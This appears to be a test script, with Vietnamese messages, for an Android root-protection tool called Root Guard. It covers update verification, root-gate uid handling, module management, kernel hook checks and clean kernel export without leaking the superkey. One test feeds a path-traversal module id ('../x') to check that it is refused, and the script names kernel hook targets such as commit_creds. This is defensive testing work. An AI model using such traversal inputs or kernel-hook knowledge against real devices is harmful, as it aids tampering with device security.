  printf '{"tag_name": "v9.9.9","assets":[{"browser_download_url": "file://%s/RootGuardK-0.19.9.kpm"},{"browser_download_url": "file://%s/SHA256SUMS.txt"}]}' "$R" "$R" > "$R/latest"
  echo "0.19.9 $(uname -r | cut -d. -f1,2) " > "$R/tested"
  up() { RG_UPDATE_TEST=1 RG_UPDATE_API="file://$R/latest" RG_UPDATE_PREFIX="file://$R/" RG_KPM_TESTED="file://$R/tested" RG_DL="$W/dl" RUNK="${2:-0.19.0}" lib 'upd_client() { UPC=curl; }; kpm_dump() { echo "begin RootGuardK $RUNK"; }; APP_PKG=khong.co; '"$1"; }
  rm -f "$W/note"; o=$(up upd_check); ck "KPM mới: báo có bản mới + gửi một thông báo" 'printf "%s\n" "$o" | grep -q "^UPDATE_AVAILABLE module=- kpm=0.19.9 app=-" && grep -q "0.19.9" "$W/note"'
  rm -f "$W/note"; up upd_check >/dev/null; ck "KPM mới: mỗi bản chỉ thông báo một lần" '[ ! -e "$W/note" ]'
  o=$(up 'upd_install all'); ck "KPM mới: tải về Download, tệp tự nạp giữ nguyên" 'printf "%s\n" "$o" | grep -q "kpm=trial" && cmp -s "$R/RootGuardK-0.19.9.kpm" "$W/dl/RootGuard_update/RootGuardK-0.19.9.kpm" && [ "$(sha256sum < "$ADB/ap/kpm/RootGuardK/RootGuardK.kpm")" = "$k0" ]'
  ck "KPM mới: tải xong vẫn còn nhắc cho app" 'grep -q "kpm=0.19.9" "$W/data/update/status" && grep -qx "kd=1" "$W/data/update/status" && grep -qx "kf=0.19.0" "$W/data/update/status"'
  o=$(up 'upd_install kpm' 0.19.9); ck "KPM đang chạy thử: chỉ cách tự lưu, không tự ghi" 'printf "%s\n" "$o" | grep -q "kpm=keep" && [ "$(sha256sum < "$ADB/ap/kpm/RootGuardK/RootGuardK.kpm")" = "$k0" ]'
  mv "$R/latest" "$R/x"; up upd_check >/dev/null; ck "KPM mới: mất mạng không làm mất lời nhắc" 'grep -q "^UPDATE_AVAILABLE.*kpm=0.19.9" "$W/data/update/status"'; mv "$R/x" "$R/latest"
  echo xx >> "$R/RootGuardK-0.19.9.kpm"; rm -rf "$W/dl"; o=$(up 'upd_install all'); ck "KPM mới: sai mã SHA256 thì bỏ" 'printf "%s\n" "$o" | grep -q "UPDATE_ERROR checksum" && [ ! -e "$W/dl/RootGuard_update" ]'
  # app Tools đã gộp vào app chính: release còn kèm APK Tools cũng không cài; bảo rõ khi máy còn cài hoặc có ai gọi
  printf '\0version=0.19.9\0' > "$R/RootGuardK-0.19.9.kpm"; echo apk > "$R/RootGuard_tools_9.9.9.apk"; ( cd "$R" && sha256sum RootGuardK-0.19.9.kpm RootGuard_tools_9.9.9.apk > SHA256SUMS.txt ); cp "$R/latest" "$R/cu"
  python3 - "$R" <<'P'
import json,sys
r=sys.argv[1]; j=json.load(open(r+"/latest")); j["assets"].append({"browser_download_url":f"file://{r}/RootGuard_tools_9.9.9.apk"}); json.dump(j,open(r+"/latest","w"))
P
  export RG_PKGLIST="$W/pkgl"; T_=io.github.kduyxqlc.rgtools; printf 'com.android.shell 2000 0 /d\nio.github.kduyxqlc.rootguard 10288 0 /d\n%s 10290 0 /d\n' $T_ > "$W/pkgl"
  tl='dumpsys() { case "$2" in *rgtools) echo "    versionName=0.1.0";; esac; }; pm() { cat > /dev/null; echo "PM $*"; echo Success; }; '
  o=$(up "$tl"'upd_install all' 2>&1); ck "cập nhật tất cả: không đụng tới Tools" 'grep -q "kpm=trial" <<<"$o" && ! grep -qE "^PM |RootGuard_tools" <<<"$o"'
  # chuyển từ "có KPM mới" sang "không có gì mới": KPM 0.19.9 đã lưu tự nạp
  cp "$ADB/ap/kpm/RootGuardK/RootGuardK.kpm" "$W/k0"; cp "$R/RootGuardK-0.19.9.kpm" "$ADB/ap/kpm/RootGuardK/RootGuardK.kpm"
  o=$(up "$tl"'upd_check' 0.19.9 2>&1); ck "còn cài Tools: báo đã gộp, không coi là có bản mới" 'grep -q "Tools đã gộp vào app Root Guard" <<<"$o" && grep -q "^UPDATE_NONE" <<<"$o"'; cp "$W/k0" "$ADB/ap/kpm/RootGuardK/RootGuardK.kpm"
  o=$(up "$tl"'upd_get() { echo MANG; return 1; }; upd_install tools' 2>&1); rc=$?; ck "update install tools: một câu dễ hiểu, không ra mạng, không cài" '[ $rc != 0 ] && grep -q "Tools đã gộp vào app Root Guard" <<<"$o" && ! grep -qE "^PM |MANG|GitHub" <<<"$o"'
  o=$(up "$tl"'RG_LANG=en; upd_install tools' 2>&1); ck "update install tools: tiếng Anh" 'grep -q "now part of the Root Guard app" <<<"$o"'
  # release không kèm APK Tools (từ v0.44.0)
  mv "$R/cu" "$R/latest"; o=$(up "$tl"'upd_check' 2>&1); ck "release không có APK Tools: đọc bình thường" 'grep -q "^UPDATE_AVAILABLE module=- kpm=0.19.9 app=-" <<<"$o"'

  # uid của app đã gỡ trong danh sách cổng
  g0='pin2=1000:aa:bb\ntotp=0a0b\nmode=pin+totp\nuids=10277,2000,10288,10290\napp=10288\nprotect=10300\n'; mo='kpm_dump() { echo "lock MO maint_left=800"; }; '; khoa='kpm_dump() { echo "lock KHOA maint_left=0"; }; '
  sgl() { lib 'cat() { case "$*" in /dev/.rgk_sgreload) echo RELOAD >> "$RG_DATA/reload";; *) command cat "$@";; esac; }; '"$1"; }
  rm -f "$D/tools_uid" "$D/reload"; printf "$g0" > "$sg"; printf 'com.termux 10277 0 /d\n' >> "$W/pkgl"
  lib tl_sync; ck "Tools còn cài, nằm sau cổng: nhớ uid, không bỏ gì" '[ "$(cat "$D/tools_uid")" = 10290 ] && [ -z "$(lib sg_gone)" ]'
  sgl "$mo sg_prune"; ck "Tools còn cài: bảo trì mở cũng giữ sau cổng" '[ "$(cat "$sg")" = "$(printf "$g0")" ]'
  cp "$W/pkgl" "$W/pkgl.co"; grep -v rgtools "$W/pkgl.co" > "$W/pkgl"
  o=$(lib "$khoa cmd_sugate clean"); rc=$?; ck "Tools đã gỡ, đang khoá: báo, không ghi" '[ $rc != 0 ] && grep -q "Bị khoá" <<<"$o" && [ "$(cat "$sg")" = "$(printf "$g0")" ] && lib "$khoa cmd_sugate" | grep -q "còn uid của app đã gỡ: 10290"'
  echo "$T_,0,1,10290,0,u:r:magisk:s0" > "$ADB/ap/package_config"; o=$(sgl "$mo cmd_sugate clean"); ck "APatch vẫn cấp root cho uid cũ: giữ trong cổng" 'grep -q "Giữ lại uid 10290" <<<"$o" && [ "$(cat "$sg")" = "$(printf "$g0")" ]'; rm -f "$ADB/ap/package_config"
  : > "$W/pkgl.rong"; ck "danh sách gói rỗng hay hỏng: không kết luận là đã gỡ" '[ -z "$(RG_PKGLIST="$W/pkgl.rong" lib sg_gone)" ] && ! RG_PKGLIST="$W/pkgl.rong" lib tl_gone'
  sgl "$mo sg_prune"; ck "Tools đã gỡ: bỏ đúng uid đó, giữ mọi dòng khác, không bắt RootGuardK đọc lại" '[ "$(cat "$sg")" = "$(printf "$g0" | sed s/,10290//)" ] && [ "$(stat -c %a "$sg")" = 600 ] && [ "$(ls "${sg%/*}" | grep -c "sugate")" = 1 ] && [ ! -e "$D/reload" ] && [ ! -e "$D/tools_uid" ]'
  printf "$g0" > "$sg"; echo 10290 > "$D/tools_uid"; cp "$W/pkgl" "$W/pkgl.b"; echo 'com.moi 10290 0 /d' >> "$W/pkgl"; sgl "$mo sg_prune"; ck "uid cũ của Tools đã cấp cho app khác: vẫn bỏ ra" 'grep -qx "uids=10277,2000,10288" "$sg"'
  cp "$W/pkgl.b" "$W/pkgl"; printf "$g0" > "$sg"; echo 10277 > "$D/tools_uid"; echo 'com.termux,0,1,10277,0,x' > "$ADB/ap/package_config"; sgl "$mo sg_prune"; ck "sửa tools_uid không gỡ được cổng khỏi app đang có root" 'grep -qx "uids=10277,2000,10288" "$sg"'
  rm -f "$ADB/ap/package_config" "$D/tools_uid"; cp "$W/pkgl.co" "$W/pkgl"; printf 'pin2=x\nuids=1,2,3,4,5,6,7,8\n' > "$sg"; o=$(lib "$mo app_sync() { :; }; cmd_sugate add tools"); ck "cổng đủ 8 app: không báo nhầm là đã đưa vào" 'grep -q "đã đủ 8 app" <<<"$o" && ! grep -q 10290 "$sg"'
  # log máy thật 25/12: "Test toàn bộ" không có chỗ gõ mã; app Root Guard bị báo như app lạ; lần chặn do Khám nhân bị tính là kẻ lạ
  printf "$g0" > "$sg"; o=$(lib 'id() { echo 0; }; chmod() { :; }; cmd_sugate() { echo MO_APP; }; MODDIR_RG="$RG_DATA/mr"; mkdir -p "$MODDIR_RG/bin"; for x in rgsut rgpin; do printf "#!/bin/sh\n" > "$MODDIR_RG/bin/$x"; command chmod 755 "$MODDIR_RG/bin/$x"; done; test_sugate' </dev/null 2>&1); rc=$?; ck "test sugate không có bàn phím: bỏ qua, không mở app xác thực" '[ $rc = 0 ] && grep -q "BỎ QUA. Bài này cần bạn gõ" <<<"$o" && ! grep -q MO_APP <<<"$o"'
  ck "app Root Guard đúng chữ ký: không báo như app lạ" '[ "$(lib "app_sig_now() { echo \$RG_APP_SIG; }; printf \"a.b\n\$APP_PKG\n\n\" | su_la")" = a.b ] && [ -z "$(lib "app_sig_now() { echo \$RG_APP_SIG; }; echo \$APP_PKG | su_la")" ]'
  ck "app Root Guard sai chữ ký: vẫn báo" 'lib "app_sig_now() { echo 0bad; }; echo \$APP_PKG | su_la" | grep -q rootguard'
  ck "lần chặn do Khám nhân được ghi là diễn tập" 'grep -q "tb_run kpm_test_run" "$RG_MOD/bin/rg"'
  # môi trường shell root của Tools: gỡ app thì dọn, tệp người dùng để trong đó thì chuyển đi chứ không xoá
  mkdir -p "$D/term_tools/home/viec" "$D/term_tools/bin"; echo x > "$D/term_tools/home/viec/a"; : > "$D/term_tools/home/.gitconfig"; lib tl_sync; ck "Tools còn cài: giữ term_tools" '[ -f "$D/term_tools/home/viec/a" ]'
  cp "$W/pkgl.b" "$W/pkgl"; lib tl_sync; ck "Tools đã gỡ: dọn term_tools, giữ tệp của người dùng" '[ ! -e "$D/term_tools" ] && [ "$(cat "$D/term/home/tu-tools/viec/a")" = x ]'
  mkdir -p "$D/term_tools/home" "$D/term_tools/usr"; lib tl_sync; ck "Tools đã gỡ, nhà trống: dọn sạch" '[ ! -e "$D/term_tools" ] && [ "$(ls -d "$D"/term/home/tu-tools* | wc -l)" = 1 ]'
  # lệnh chạy ngầm dưới uid của app
  P_='ps() { printf "PID PPID UID ARGS\n10 1 10288 sh -c sleep 99\n11 300 10288 io.github.kduyxqlc.rootguard\n12 1 10277 bash\n13 1 0 sh x\n"; }; '
  ck "lệnh chạy ngầm mang uid app Root Guard: nêu đúng cái mồ côi" '[ "$(lib "$P_ app_strays")" = "sh -c sleep 99 (pid 10)" ]'
  rm -rf "${D:?}/term" "${D:?}/term_tools" "${D:?}/tools_uid" "$sg"; unset RG_PKGLIST
  # tự tay Install bản mới: hỏng một lần là cất, bản cũ thì hai lần như trước
  echo 0 > "$W/data/boot_count"; lib boot_ok; lib boot_safety; ck "KPM không đổi: đếm khởi động như thường" '[ "$(cat "$W/data/boot_count")" = 1 ]'
  lib boot_ok; echo v2 >> "$ADB/ap/kpm/RootGuardK/RootGuardK.kpm"; lib boot_safety; a1=$([ -e "$ADB/ap/kpm/RootGuardK/disable" ] && echo 1 || echo 0); lib boot_safety
  ck "KPM vừa thay: khởi động hỏng một lần là cất" '[ "$a1" = 0 ] && [ -e "$ADB/ap/kpm/RootGuardK/disable" ]'
  rm -rf "$ADB/ap" "$W/data/update" "$W/data/kpm_good" "$W/data/kpm_parked_reason"; echo 0 > "$W/data/boot_count"

  # SukiSU: câu trả lời của KPM hiện thành thông báo (SukiSU chỉ ghi "Thành công")
  tr_() { lib 'RT=ksu; SU_ST=$RG_DATA/su_watch; mkdir -p $SU_ST; post_note() { echo "NOTE$NOTE_ID $2"; }; kp_tra "'"$1"'" 100'; }
  o=$(tr_ '<4>[  512.123456] rgk: rgk: MO BAO TRI 15 phut - chi nhan APatch va app Root Guard'); ck "KPM trả lời maint: báo lên màn hình" 'grep -q "^NOTE7 Đã mở bảo trì 15 phút" <<<"$o"'
  o=$(tr_ '[   12.1] rgk: rgk: MO BAO TRI 15 phut'); ck "KPM: dòng nhật ký cũ thì không báo" '[ -z "$o" ]'
  o=$(tr_ '[  512.1] rgk: RootGuardK 0.24.11 che do=CHAN khoa=KHOA bao_tri_con=0s cong_root=MO con=130s kp=e00'); ck "KPM trả lời status: nói bằng chữ" 'grep -q "0.24.11: đang chặn. Bảo trì: đóng. Cổng root: mở, còn 3 phút" <<<"$o"'
  o=$(tr_ '[  512.1] rgk: RootGuardK 0.24.11 che do=CHAN khoa=KHOA bao_tri_con=0s cong_root=DONG con=0s kp=e00\\x0a(khong hieu lenh - lenh: maint)'); ck "KPM: gõ lệnh lạ thì nói không hiểu" 'grep -q "Không hiểu lệnh" <<<"$o"'
  o=$(tr_ '[  512.1] rgk: rgk: SAI ma (3/10)'); ck "KPM: sai PIN thì nói lần thứ mấy" 'grep -q "SAI PIN hoặc mã (lần 3/10)" <<<"$o"'

  # rguard module: ai tắt, bật tắt qua công cụ của trình quản lý root, tin và bật lại
  printf '#!/bin/sh\n[ "$1" = module ] || exit 1\ncase "$2" in enable) rm -f "$M/$3/disable";; disable) : > "$M/$3/disable";; uninstall) : > "$M/$3/remove";; undo-uninstall) rm -f "$M/$3/remove";; esac\n' > "$W/bin/ksgia"; chmod 755 "$W/bin/ksgia"
  mo() { M="$MODS" lib 'export M; RT_D=ksgia; app_sync() { :; }; kpm_dump() { '"${KD:-:}"'; }; kpm_giu_co() { '"${GC:-true}"'; }; '"$1"; }
  for x in zn.ab la; do mkdir -p "$MODS/$x"; printf 'id=%s\nname=Ten\t%s\nversion=1.2\ndescription=mo ta\n' $x $x > "$MODS/$x/module.prop"; done; mkdir -p "$W/data/pending" "$W/data/approved"
  : > "$MODS/zn.ab/disable"; : > "$W/data/pending/zn.ab.disabled_by_rg"; echo "12-27 16:42 bản cập nhật - NGUY HIỂM" > "$W/data/pending/zn.ab"; echo "báo cáo dài" > "$W/data/pending/zn.ab.report"; : > "$MODS/la/disable"; touch -d '1970-01-21' "$MODS/la/disable"
  o=$(mo 'cmd_module may'); ck "mô-đun: Root Guard tắt thì có lý do, id có dấu chấm vẫn thấy" 'grep -qP "^zn\.ab\tTen zn\.ab\t1\.2\toff\trg\t\d+\t1\t12-27 16:42 bản cập nhật - NGUY HIỂM\tmo ta$" <<<"$o"'
  ck "mô-đun: tắt lúc máy đang khởi động thì nói vậy" 'grep -qP "^la\t.*\toff\tboot\t0\t0\t\t" <<<"$o"'
  o=$(mo 'cmd_module list'); ck "mô-đun: danh sách bằng chữ" 'grep -q "\[tắt\] Ten zn.ab 1.2 (zn.ab) - Root Guard tắt" <<<"$o"'
  o=$(mo 'cmd_module info zn.ab'); ck "mô-đun: xem được báo cáo" 'grep -q "báo cáo dài" <<<"$o"'
  o=$(KD='echo "lock KHOA maint_left=0"' mo 'cmd_module on zn.ab'); ck "mô-đun: bản cách ly kiểu cũ mà đang khoá thì đòi bảo trì, giữ nguyên tắt" '[ "$(tail -n1 <<<"$o")" = KHOA ] && [ -e "$MODS/zn.ab/disable" ]'
  echo 3:a:b > "$W/data/approved/.cl_zn.ab"; o=$(KD='echo "lock KHOA maint_left=0"' mo 'cmd_module on zn.ab'); ck "mô-đun: tin và bật lại không cần bảo trì" '[ "$(tail -n1 <<<"$o")" = OK ] && [ ! -e "$MODS/zn.ab/disable" ] && [ -s "$W/data/approved/.cl_zn.ab" ]'
  o=$(mo 'cmd_module may'); ck "mô-đun: bật lại rồi thì ghi chờ khởi động" 'grep -qP "^zn\.ab\t.*\ton\tcho\t" <<<"$o"'
  : > "$MODS/zn.ab/disable"; o=$(mo 'cmd_module on zn.ab'); ck "mô-đun: đang không khoá thì duyệt luôn" '[ "$(tail -n1 <<<"$o")" = OK ] && [ ! -e "$W/data/pending/zn.ab" ] && grep -q ^3: "$W/data/approved/zn.ab" && [ ! -e "$W/data/approved/.cl_zn.ab" ]'
  o=$(mo 'cmd_module off zn.ab; cmd_module may'); ck "mô-đun: tắt trong app thì ghi là bạn tắt" 'grep -qP "^zn\.ab\t.*\toff\tapp\t" <<<"$o"'
  o=$(mo 'cmd_module rm la; cmd_module may; cmd_module undo la; cmd_module off root_guard; cmd_module on "../x"'); ck "mô-đun: gỡ, hoàn tác, không đụng Root Guard, id lạ bị chối" 'grep -qP "^la\t.*\trm\t" <<<"$o" && [ ! -e "$MODS/la/remove" ] && grep -q "^LOI self" <<<"$o" && grep -q "^LOI id" <<<"$o"'
  rm -rf "$MODS/zn.ab" "$MODS/la" "$W/data/pending"/zn.ab* "$W/data/approved"/*zn.ab "$W/data/mod_off"

  # KPM đang nghỉ: nói đang nghỉ và cách đánh thức, không nói chưa nạp; SukiSU có hướng dẫn riêng
  o=$(lib 'cat() { case "$1" in /dev/.rgk_nghi_*) T9=${1#/dev/.rgk_nghi_};; *) command cat "$@";; esac; }; dmesg() { echo "<4>[1.0] rgk-dump_$T9 nghi 420"; }; kpm_dump() { :; }; cmd_kpm log')
  ck "KPM đang nghỉ: chỉ cách gõ thuc" 'grep -q "NGHỈ.*Gõ thuc.*8 phút" <<<"$o"'
  o=$(lib 'dmesg() { :; }; kpm_dump() { :; }; cmd_kpm log'); ck "KPM không có: báo chưa nạp" 'grep -q "chưa nạp" <<<"$o"'
  o=$(lib 'RT=ksu; run_kpm=0.24.9; kpm_steps'); ck "SukiSU: nghi rồi Cài KPM, không nhắc APatch" 'grep -q "Thực thi: nghi" <<<"$o" && grep -q "KHÔNG bấm Gỡ cài đặt" <<<"$o" && ! grep -q APatch <<<"$o"'

  # hướng dẫn nạp bản mới: không bao giờ bảo Dỡ bỏ; lệnh giải thích lỗi
  o=$(lib 'run_kpm=0.19.0; kpm_dump() { echo "lock2 rdev=1 lsm=11"; }; kpm_steps'); ck "bản đang chạy cũ: chỉ maint + Cài đặt" 'grep -q "Điều khiển: maint" <<<"$o" && ! grep -q "Điều khiển: nghi" <<<"$o" && grep -q "KHÔNG bấm Dỡ bỏ" <<<"$o"'
  o=$(lib 'run_kpm=0.20.1; kpm_dump() { echo "lock2 rdev=1 lsm=11 nghi=1"; }; kpm_steps'); ck "bản biết nghỉ: nghi rồi Load" 'grep -q "Điều khiển: nghi" <<<"$o" && grep -q "KHÔNG bấm Dỡ bỏ" <<<"$o"'
  kw() { lib 'dmesg() { echo "$DM"; }; kpm_dump() { echo "lock KHOA maint_left=0"; echo "#5 LOCK_BLOCKED pid=9 comm=cp uid=0 x=1 '"$1"'"; }; kpm_why'; }
  ck "giải thích lỗi: -5 khi cài KPM" 'DM= kw /adb/ap/kpm/RootGuardK/RootGuardK.kpm.tmp | grep -q "CHÚ Ý.*-5"'
  ck "giải thích lỗi: APatch tự cập nhật, phân vùng, module" 'DM= kw /adb/ap/bin/busybox | grep -q "chương trình của APatch" && DM= kw "(phan vung boot/vbmeta/dtbo)" | grep -q "ghi phân vùng" && DM= kw /adb/modules/root_guard/disable | grep -q "module Root Guard"'
  ck "giải thích lỗi: KernelPatch khác bản" 'DM="rgk: tu choi nap: KernelPatch d00 khac" kw /x | grep -q "khác bản 0.14.0"'

  # diễn tập cảnh báo luôn gửi thông báo thật và kiểm nó có hiện
  rm -f "$W/note"; printf '#!/bin/sh\n[ "$1" = notification ] && cat %s/note 2>/dev/null\nexit 0\n' "$W" > "$W/bin/dumpsys"
  o=$(lib 'APP_PKG=khong.co; : > "$RG_DATA/notify_off"; test_canhbao'); ck "diễn tập cảnh báo: gửi thông báo thật, kể cả khi đang tắt thông báo" 'grep -q "Diễn tập cảnh báo" "$W/note" && printf "%s\n" "$o" | grep -q "BẮT ĐƯỢC\] thông báo"'
  printf '#!/bin/sh\nexit 0\n' > "$W/bin/dumpsys"
  o=$(lib 'APP_PKG=khong.co; test_canhbao'); ck "diễn tập cảnh báo: thông báo không hiện thì báo LỌT + cách sửa" 'printf "%s\n" "$o" | grep -q "LỌT\] thông báo" && printf "%s\n" "$o" | grep -q "Không làm phiền"'; rm -f "$W/data/notify_off"

  # dựng bộ công cụ không được mở shell khi đường dẫn lạ
  lib "( TB_=1; cmd_term /tmp/la ); echo ma=\$?" > "$W/tb" < /dev/null 2>&1; ck "dựng công cụ: đường lạ thì thôi, không mở shell" 'grep -qx "ma=1" "$W/tb"'

  # khởi động lại phải chờ app cài xong
  mkdir -p "$W/data/update"; ( exec -a "rg update _apk x" sleep 3 ) & ap=$!; echo $ap > "$W/data/update/apk.pid"; sleep 0.3; t0=$(date +%s); lib apk_wait > "$W/aw"
  ck "chờ app cài xong rồi mới khởi động lại" '[ $(( $(date +%s) - t0 )) -ge 2 ] && grep -q "chờ app\|Waiting" "$W/aw"'
  echo 1 > "$W/data/update/apk.pid"; t0=$(date +%s); lib apk_wait; ck "tệp pid cũ thì không chờ" '[ $(( $(date +%s) - t0 )) -le 1 ]'; rm -rf "$W/data/update"

  # rguard job: tiến độ cho app
  o=$(rg job check); ck "job: có mở đầu, tiến độ, kết thúc" 'printf "%s\n" "$o" | head -n1 | grep -qx "@S" && printf "%s\n" "$o" | grep -q "^@P 9 10 " && printf "%s\n" "$o" | tail -n1 | grep -qE "^@E [0-9]+$"'
  ck "job: gõ tay thì không in dòng máy" '! rg check | grep -q "^@"'
  o=$(rg job log "a b;c"); ck "job: đối số giữ nguyên, mã thoát đúng" 'printf "%s\n" "$o" | tail -n1 | grep -q "^@E "'
  o=$(rg job khong-co); ck "job: lệnh lạ trả lỗi" 'printf "%s\n" "$o" | tail -n1 | grep -qx "@E 1"'
  ck "job: lệnh cần gõ phím bị từ chối" '! rg job run x >/dev/null'
  # việc dài: đang chạy thì từ chối việc khác, dừng được
  printf '#!/bin/sh\nsleep 30\n' > "$W/bin/getprop"; ( rg job check > "$W/j1" ) & jp=$!; sleep 1.5
  ck "job: đang bận thì báo việc đang chạy" 'rg job status | grep -q "^@B check"'
  rg job stop; wait $jp; ck "job: dừng được, có kết thúc" 'tail -n1 "$W/j1" | grep -qx "@E 143"'
  o=$(RG_JOB_MAX=2 rg job check); ck "job: kiểm tra bị kẹt thì tự dừng, nói rõ, ghi lệnh kẹt" 'tail -n1 <<<"$o" | grep -qx "@E 124" && grep -q "Kiểm tra bị kẹt" <<<"$o" && grep -q "bị kẹt quá 2 giây.*getprop" "$W/data/guard.log" && ! rg job stop | grep -q . && [ ! -e "$W/data/job/pid" ]'
  printf '#!/bin/sh\nexit 0\n' > "$W/bin/getprop"; pkill -f "^sleep 30$"
  o=$(RG_JOB_MAX=40 rg job check); ck "job: xong sớm thì không để lại đồng hồ chờ" 'tail -n1 <<<"$o" | grep -qE "^@E [0-2]$" && ! pgrep -f "^sleep 40$" >/dev/null'
  ( exec -a shizuku_server sleep 20 ) & zp=$!; sleep 0.3; ck "Shizuku chạy bằng root: báo" 'rg check 2>/dev/null | grep -q "Shizuku đang chạy bằng ROOT"'; kill $zp 2>/dev/null; wait $zp 2>/dev/null
  ck "không có Shizuku: không báo" '! rg check 2>/dev/null | grep -q "Shizuku"'

  # một việc, nhiều nơi cùng xem; bản trong terminal bỏ dòng máy
  o=$(rg job check > /dev/null; lib 'JF_H=1; job_follow; echo "rc=$JF_RC"')
    ck "job xem: chỉ chữ cho người đọc, đúng mã thoát" 'printf "%s\n" "$o" | tail -n1 | grep -q "rc=[0-9]*$" && ! printf "%s\n" "$o" | sed "s/^.*\[K//" | grep -qE "^@[A-Z]"'
  mkdir -p "$W/data/job"; printf '@S\ndong 1\ndo' > "$W/data/job/out"; ( sleep 1; printf 'ng 2\n@E 7\n' >> "$W/data/job/out" ) & o=$(lib 'job_on() { return 0; }; job_follow'); wait
  ck "job: dòng ghi dở được ghép lại" 'printf "%s\n" "$o" | grep -qx "dong 2" && printf "%s\n" "$o" | tail -n1 | grep -qx "@E 7"'
  ck "job từ terminal: chỉ trong terminal của app, không nhận tên lạ" '! lib "RG_APPTERM=1; job_wants check" </dev/null'

  # khám nhân bằng bảng tên hàm và cấu hình giả
  printf '0 T %s\n' commit_creds do_filp_open cap_task_fix_setuid dentry_path_raw ktime_get_seconds filp_open filp_close fput selinux_inode_create.llvm.77 selinux_inode_link.cfi_jt > "$W/ks"; printf 'CONFIG_KALLSYMS_ALL=y\nCONFIG_DEVMEM=y\nCONFIG_RKP=y\n' > "$W/kc"
  export KH_SYM="$W/ks" KH_CFG="$W/kc"; o=$(rg kernel); unset KH_SYM KH_CFG
  ck "khám nhân: nhận tên có đuôi LTO, bỏ ô bảng nhảy, nêu đúng chỗ thiếu" 'printf "%s\n" "$o" | grep "Không móc được:" | grep -q " inode_link " && ! printf "%s\n" "$o" | grep "Không móc được:" | grep -q " inode_create "'
  ck "khám nhân: báo lớp bảo vệ của hãng, mục nguy hiểm, lưu để gửi" 'printf "%s\n" "$o" | grep -q "Samsung-RKP" && printf "%s\n" "$o" | grep -q "DEVMEM" && grep -q "^== Kết luận: thiếu" "$W/data/kernel.txt" && ! grep -q "ĐẠT" "$W/data/kernel.txt"'

  # móc đổi uid: chốt nào chạy cũng được, chỉ còn chốt cũ thì nói đúng như vậy (issue #130), không chốt nào thì mới báo thiếu
  km() { KH_SYM="$W/ks" KH_CFG="$W/kc" lib "kpm_dump() { printf 'begin RootGuardK 0.21.1\nlock KHOA maint_left=0 boot_parts=6 hooks=11\nlock3 lv=0 me=2 anc=1 lin=1\nlock4 sel=7ff/7ff sec=7ff/7ff khac=$1 kp=e00 fs=58000051/58000051\nlock5 ev=post-fs-data at=12 now=99\ncounts setuid_ok=0 ap_write=3 MEM_BLOCKED=0\n'; }; kh_probe() { :; }; $2"; }
  ck "khám nhân: móc đổi uid đủ, chỉ chốt cũ, không chốt nào" 'km bd/ff cmd_kernel | grep -q "Mọi móc đều chạy thật" && km 3d/7f cmd_kernel | grep -q "chỉ còn chốt cũ" && km 3d/7f cmd_kernel | grep -q "Mã chẩn đoán: .*khac=3d/7f" && km 3c/ff cmd_kernel | grep -q "KHÔNG chạy: setuid"'
  o=$(km bd/ff kn_diag)
  ck "khám nhân: tự ghi đủ chi tiết, không phải hỏi lại" 'printf "%s\n" "$o" | grep -q "post-fs-data ở giây 12" && printf "%s\n" "$o" | grep -q "^· lock4 .*fs=58000051" && printf "%s\n" "$o" | grep -q "^· ap_write=3$" && printf "%s\n" "$o" | grep -q "KPM khác:"'

  # lấy nhân gốc: kptools giả. "vá" = có chữ KP1158 + khoá; gỡ được thì xuất bản sạch, không gỡ được thì KHÔNG xuất
  cat > "$W/kpt" <<'K'
#!/bin/sh
if [ "$1" = unpack ]; then cp "$2" kernel; exit; fi
[ "$1" = -u ] && { if [ -e "$HONG" ]; then cp "$3" "$5"; else sed '/KP1158/d' "$3" > "$5"; fi; exit 0; }
if grep -q KP1158 "$2"; then echo patched=true; echo superkey=BiMat; else echo patched=false; fi
K
  chmod 755 "$W/kpt"; printf 'Linux version 4.19.113 x\nKP1158 BiMat\n' > "$W/boot"; export KH_KPT="$W/kpt" KH_BOOT="$W/boot" RG_DL="$W/dl" HONG="$W/hong"; rm -rf "$W/dl" "$W/hong"
  o=$(rg kernel xuat); ck "lấy nhân gốc: boot đã vá thì gỡ sạch rồi mới xuất, không in superkey" 'printf "%s\n" "$o" | grep -q "ĐÃ vá" && [ "$(gzip -dc "$W"/dl/RootGuard_kernel/*.gz)" = "Linux version 4.19.113 x" ] && ! printf "%s\n" "$o" | grep -q BiMat'
  rm -rf "$W/dl"; : > "$W/hong"; o=$(rg kernel xuat); ck "lấy nhân gốc: gỡ không sạch thì không xuất tệp nào" 'printf "%s\n" "$o" | grep -q "^\[DỪNG\]" && ! ls "$W"/dl/RootGuard_kernel/* >/dev/null 2>&1 && ! printf "%s\n" "$o" | grep -q BiMat && ! ls -d "$W"/data/.kx.* >/dev/null 2>&1'
  unset KH_KPT KH_BOOT RG_DL HONG
  # không có APatch: Magisk dùng magiskboot; KernelSU không có công cụ thì chỉ dẫn; boot lạ còn dấu APatch vẫn không xuất
  mkdir -p "$W/adb/magisk"; printf '#!/bin/sh\ncp "$2" kernel\n' > "$W/adb/magisk/magiskboot"; chmod 755 "$W/adb/magisk/magiskboot"; export RG_DL="$W/dl" KH_BOOT="$W/boot"; rm -rf "$W/dl"
  o=$(rg kernel xuat); ck "Magisk: boot còn dấu APatch thì không xuất" 'printf "%s\n" "$o" | grep -q "^\[DỪNG\]" && [ -z "$(ls "$W/dl/RootGuard_kernel" 2>/dev/null)" ]'
  echo 'Linux version 4.19.113 x' > "$W/boot"; o=$(rg kernel xuat); ck "Magisk: tách nhân bằng magiskboot" 'printf "%s\n" "$o" | grep -q "KERNEL_OUT RootGuard_kernel_" && zcat "$W"/dl/RootGuard_kernel/*.gz | grep -q "4.19.113"'
  KH_SYM="$W/ks" KH_CFG="$W/kc" rg kernel > "$W/o"; ck "Magisk: khám nhân không khuyên nạp RootGuardK" 'grep -q "Máy không dùng APatch" "$W/o" && ! grep -q "Load thử rồi" "$W/o"'
  printf 'MAGISK_VER="27.0"\nMAGISK_VER_CODE=27000\n' > "$W/adb/magisk/util_functions.sh"; ck "ghi trình root và phiên bản: Magisk" 'rg device | grep -q "^root Magisk 27.0 (27000)"'
  rm -rf "$W/adb/magisk" "$W/dl"; mkdir -p "$W/adb/ksu"; o=$(rg kernel xuat); ck "KernelSU: không có công cụ thì chỉ cách khác" 'printf "%s\n" "$o" | grep -q "dán link ROM gốc"'
